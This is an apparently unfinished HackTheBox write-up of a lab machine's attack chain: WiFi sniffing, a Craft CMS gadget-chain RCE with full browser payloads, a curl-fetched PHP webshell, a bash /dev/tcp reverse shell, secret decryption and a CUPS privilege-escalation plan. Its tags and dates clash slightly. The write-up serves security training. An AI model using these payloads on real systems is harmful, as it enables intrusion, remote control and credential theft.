+++
title = "HTB Layover — Writeup"
date = 2026-09-26
draft = false
tags = ["hackthebox", "windows", "privesc"]
+++

## HTB Writeup — Layover

- **IP:** `10.129.121.201` (rotated from `10.129.121.197` mid-engagement after reset)
- **Hostname:** `portal.international.htb`
- **OS:** Linux
- **Difficulty:** Medium
- **Status:** In progress — User flag pending final SSH confirmation, Root pending (CUPS LPE identified, not yet executed)

---

## Table of Contents

1. [Enumeration & RDP Foothold](#1-enumeration--rdp-foothold)
2. [Internal WiFi Discovery](#2-internal-wifi-discovery)
3. [WiFi Credential Capture via Monitor Mode](#3-wifi-credential-capture-via-monitor-mode)
4. [Craft CMS Admin Access](#4-craft-cms-admin-access)
5. [Craft CMS Remote Code Execution](#5-craft-cms-remote-code-execution)
6. [Webshell Deployment & Reverse Shell](#6-webshell-deployment--reverse-shell)
7. [.env Dump & Database Credential Decryption](#7-env-dump--database-credential-decryption)
8. [SSH Access as aporter](#8-ssh-access-as-aporter)
9. [Privilege Escalation — CUPS CVE-2026-34990](#9-privilege-escalation--cups-cve-2026-34990)
10. [Attack Chain Summary](#10-attack-chain-summary)

---

## 1. Enumeration & RDP Foothold

Credentials for an RDP jumpbox were provided out of band:

```
contractor / Contractor2026!
```

Connected from macOS using Microsoft's native RDP client (Windows App), after `xfreerdp` repeatedly failed locally with:

```
[ERROR][com.freerdp.client.x11] - [xf_setup_x11]: failed to open display:
[ERROR][com.freerdp.core] - [freerdp_connect_begin]: ERRCONNECT_PRE_CONNECT_FAILED
```

(No X server available on the Mac — `xfreerdp`'s X11 backend requires one. Switched to the GUI client instead.)

Lands on a desktop named `airside-ws01`. Privilege check:

```bash
sudo -l
```

`contractor` has unrestricted sudo rights — immediate local root on the jumpbox itself (not the real target, but useful as a pivot point for tooling).

```bash
sudo -i
```

---

## 2. Internal WiFi Discovery

The jumpbox has two wireless interfaces not reachable from the outside:

```bash
nmcli device status
iw dev
```

```
wlan2   wifi   disconnected
wlan3   wifi   disconnected
eth0    ethernet   unmanaged
```

`wlan2` was used for association, `wlan3` reserved for monitor-mode sniffing.

An open network is visible:

```bash
nmcli device wifi list
```

```
SSID                     MODE   CHAN  SECURITY
HTB International WiFi   Infra  6     --
```

No encryption (`key_mgmt=NONE`). Also found a browser policy hinting at the internal captive portal:

```bash
cat /etc/chromium/policies/managed/layover-portal.json
```

Connected:

```bash
nmcli device wifi connect 'HTB International WiFi' ifname wlan2
ip a show wlan2
ip route
```

```
wlan2: inet 10.13.37.182/24
default via 10.13.37.1 dev wlan2
```

Note: this internal subnet has **no route back to the HTB VPN pool** (`10.10.x.x`) — pinging your own attack-box VPN IP from inside the target fails by design and is expected, not a fault.

---

## 3. WiFi Credential Capture via Monitor Mode

Put the second interface into monitor mode on the same channel as the associated interface:

```bash
ip link set wlan3 down
iw dev wlan3 set type monitor
ip link set wlan3 up
iw dev wlan3 set channel 6
```

Captured traffic:

```bash
tshark -i wlan3 -f "tcp port 80" -w /root/capture.pcap
```

Let it sit until a login POST was observed, then extracted and decoded the captive-portal credentials from the pcap (HTTP POST body, URL-encoded plaintext — network is unencrypted so this was visible in the clear).

Credentials recovered for the internal Craft CMS admin panel.

---

## 4. Craft CMS Admin Access

`curl -sI` against the portal revealed the backend:

```
Server: nginx
X-Powered-By: Craft CMS
```

Logged in to the admin panel (reachable only from inside the internal network, i.e. while RDP'd in and WiFi-connected):

```
http://portal.international.htb/admin/login
```

Credentials captured from WiFi sniffing authenticated successfully.

---

## 5. Craft CMS Remote Code Execution

The installed Craft CMS version is vulnerable to an **authenticated RCE via malicious attached Behavior**, abusing Yii2's `AttributeTypecastBehavior` to redirect execution through a gadget class (`Psy\Readline\Hoa\ConsoleProcessus::execute`).

Exploited entirely from the browser's DevTools console against the admin session (Chrome blocks console paste by default — typed `allow pasting` to proceed).

**Blind confirmation (time-based):**

```js
(async () => {
  const csrf = window.Craft.csrfTokenValue;
  const b = { elementType: "craft\\elements\\Category", siteId: 1, search: "",
  condition: { class: "craft\\elements\\conditions\\ElementCondition", elementType: "craft\\elements\\Category",
  fieldLayouts: [ { "as rce": { "__class": "yii\\behaviors\\AttributeTypecastBehavior",
  "__construct()": [ { attributeTypes: { typecastBeforeSave: ["Psy\\Readline\\Hoa\\ConsoleProcessus","execute"] },
  typecastBeforeSave: "sleep 5" } ] }, "on *": "self::beforeSave" } ] } };
  const url='/index.php?p=admin/actions/element-search/search';
  const t0 = performance.now();
  const r = await fetch(url,{method:'POST',headers:{'Content-Type':'application/json','Accept':'application/json','X-CSRF-Token':csrf},body:JSON.stringify(b)});
  return `status=${r.status} elapsed=${Math.round(performance.now()-t0)}ms`;
})()
```

```
status=500 elapsed=5148ms
```

The 500 is expected — the gadget chain throws after `execute()` runs, but the delay confirms the command executed first. **Blind RCE confirmed.**

Note: the `__construct()` block is the key part of the payload — it's what redirects `typecastBeforeSave` through the `Psy\Readline\Hoa\ConsoleProcessus::execute` gadget. A simplified payload without it typecasts the string harmlessly and does nothing (confirmed during testing — returned instantly with no delay).

Also note: the pretty/clean route `/admin/actions/element-search/search` returns `400 Bad Request` on this install — the working endpoint requires the raw query-string form `/index.php?p=admin/actions/element-search/search`.

---

## 6. Webshell Deployment & Reverse Shell

Hosted a one-line webshell locally:

```bash
cat > shell.php << 'EOF'
<?php system($_GET['cmd']); ?>
EOF
python3 -m http.server 8080
```

Weaponized the same gadget chain to pull it and overwrite the portal's `index.php`:

```js
(async () => {
  const csrf = window.Craft.csrfTokenValue;
  const fire = (cmd) => {
    const b = {
      elementType: "craft\\elements\\Category", siteId: 1, search: "",
      condition: { class: "craft\\elements\\conditions\\ElementCondition", elementType: "craft\\elements\\Category",
      fieldLayouts: [{
        "as rce": { "__class": "yii\\behaviors\\AttributeTypecastBehavior",
          "__construct()": [{
            attributeTypes: { typecastBeforeSave: ["Psy\\Readline\\Hoa\\ConsoleProcessus", "execute"] },
            typecastBeforeSave: cmd
          }]
        },
        "on *": "self::beforeSave"
      }]
    };
    const url = '/index.php?p=admin/actions/element-search/search';
    return fetch(url, { method: 'POST', headers: { 'Content-Type': 'application/json', 'Accept': 'application/json', 'X-CSRF-Token': csrf }, body: JSON.stringify(b) }).then(r => r.text());
  };
  const result = await fire("curl http://10.13.37.182:8080/shell.php --output /var/www/portal/web/index.php");
  console.log(result);
})();
```

Server log confirmed the pull:

```
10.13.37.10 - - [17/Oct/2026 11:07:48] "GET /shell.php HTTP/1.1" 200 -
```

Tested execution:

```bash
curl "http://portal.international.htb/index.php?cmd=id"
```

```
uid=33(www-data) gid=33(www-data) ...
```

Popped an interactive reverse shell (note: spaces must be `+`-encoded, not `%20` — Craft expects form-style URL encoding here):

```bash
nc -lvnp 5555
```
```bash
curl -s "http://portal.international.htb/index.php?cmd=bash+-c+'bash+-i+>%26+/dev/tcp/10.13.37.182/5555+0>%261'"
```

Shell received as `www-data`.

---

## 7. .env Dump & Database Credential Decryption

```bash
cat /var/www/portal/.env
```

```
CRAFT_SECURITY_KEY=IGckihiFK64_lrSgJJ6QLkiPz-ow13Lr
CRAFT_DB_DRIVER=mysql
CRAFT_DB_SERVER=127.0.0.1
CRAFT_DB_DATABASE=craft
CRAFT_DB_USER=craftuser
CRAFT_DB_PASSWORD=CraftDB_pw_2026
```

Enumerated tables for anything non-standard:

```bash
mysql -h127.0.0.1 -ucraftuser -pCraftDB_pw_2026 craft -e "SHOW TABLES;"
```

Found a custom table amid the standard Craft schema: `htbairways_settings`.

```bash
mysql -h127.0.0.1 -ucraftuser -pCraftDB_pw_2026 craft -e "SELECT * FROM htbairways_settings;"
```

```
id | name              | value
1  | mailRelayPassword | u0E7OgbBeWhhPn1HajsFMDg0ZDJhNzUwZTUyNGMxYjBlZDk0MGFkZWE5MmEyMzc0ZjhmMmM4OGNiNTRiNDAzZTA2YWFjM2U5OWU2YWIzMGUPrGNmIwqUOPL3Y0gahxRF5wvwsBHdA3Pf4+d1XnQ4I3W/cqDF7Pr/58qVfPoNl5w=
2  | mailRelayHost     | mail.htbairways.htb
3  | mailRelayPort     | 587
4  | mailRelayUser     | aporter
```

The `mailRelayPassword` value is a Craft/Yii `Security::encryptByKey` blob (base64), decryptable using `CRAFT_SECURITY_KEY` from `.env` since Craft encrypts all app secrets with one static app-wide key rather than per-secret material:

```bash
php -r 'require "/var/www/portal/vendor/autoload.php"; $s = new yii\base\Security(); $key = "IGckihiFK64_lrSgJJ6QLkiPz-ow13Lr"; $blob = "u0E7OgbBeWhhPn1HajsFMDg0ZDJhNzUwZTUyNGMxYjBlZDk0MGFkZWE5MmEyMzc0ZjhmMmM4OGNiNTRiNDAzZTA2YWFjM2U5OWU2YWIzMGUPrGNmIwqUOPL3Y0gahxRF5wvwsBHdA3Pf4+d1XnQ4I3W/cqDF7Pr/58qVfPoNl5w="; echo $s->decryptByKey(base64_decode($blob), $key), "\n";'
```

Decrypts to the plaintext mail relay password (value captured during the session, used in step 8).

**Why this works:** the encryption only protects the secret from someone with DB access but no app/file access. Once RCE gave file-read on `.env`, both halves (key + ciphertext) were in hand simultaneously, making the "encryption" moot.

---

## 8. SSH Access as aporter

`mailRelayUser` from the settings table (`aporter`) suggested password reuse. Authenticated over SSH using the decrypted mail relay password:

```bash
ssh aporter@portal.international.htb
```

```bash
cat user.txt
```

*(User flag pending final confirmation of this session in-progress.)*

---

## 9. Privilege Escalation — CUPS CVE-2026-34990

Checked sudo rights (none usable) and running services as `aporter`:

```bash
sudo -l
ps aux | grep cups
cups-config --version
```

```
/usr/sbin/cupsd -f
2.4.16
```

CUPS `2.4.16` is vulnerable to **CVE-2026-34990** — a local privilege escalation via `Authorization: Local` auth-token replay. A local attacker captures the token (e.g. by running a rogue IPP listener while the CUPS admin web UI is accessed), replays it to register a malicious printer with a `file://` device URI, and triggers a print job to achieve a privileged file write — commonly used to drop a sudoers rule.

```bash
git clone https://github.com/Noorkhalel/CVE-2026-34990-CUPS-LPE-PoC
cd CVE-2026-34990-CUPS-LPE-PoC
```

*(Execution and root flag capture pending — PoC usage to be run and documented next.)*

Target write once a primitive is confirmed:

```
aporter ALL=(ALL) NOPASSWD: ALL
```

```bash
sudo -s
```

---

## 10. Attack Chain Summary

```
RDP foothold (contractor / Contractor2026!) → airside-ws01
        ↓
sudo -l → unrestricted → local root on jumpbox (pivot point only)
        ↓
wlan2/wlan3 enumerated → open "HTB International WiFi" (channel 6, no encryption)
        ↓
wlan2 associated, wlan3 → monitor mode, same channel
        ↓
tshark capture → plaintext HTTP POST creds for Craft CMS admin panel
        ↓
Logged in to /admin/login on portal.international.htb
        ↓
Craft CMS authenticated RCE (malicious Behavior → AttributeTypecastBehavior
  → Psy\Readline\Hoa\ConsoleProcessus::execute gadget)
        ↓
Blind time-based confirmation (sleep → ~5000ms delay)
        ↓
Weaponized: curl-pulled webshell overwritten onto index.php
        ↓
Reverse shell → foothold as www-data
        ↓
.env dump → CRAFT_SECURITY_KEY + DB creds
        ↓
MySQL → htbairways_settings table → encrypted mailRelayPassword
        ↓
yii\base\Security::decryptByKey() using leaked security key → plaintext password
        ↓
SSH as aporter (password reuse via mailRelayUser) → user.txt
        ↓
CUPS 2.4.16 → CVE-2026-34990 (auth-token replay, file:// printer LPE)
        ↓
root.txt — pending
```
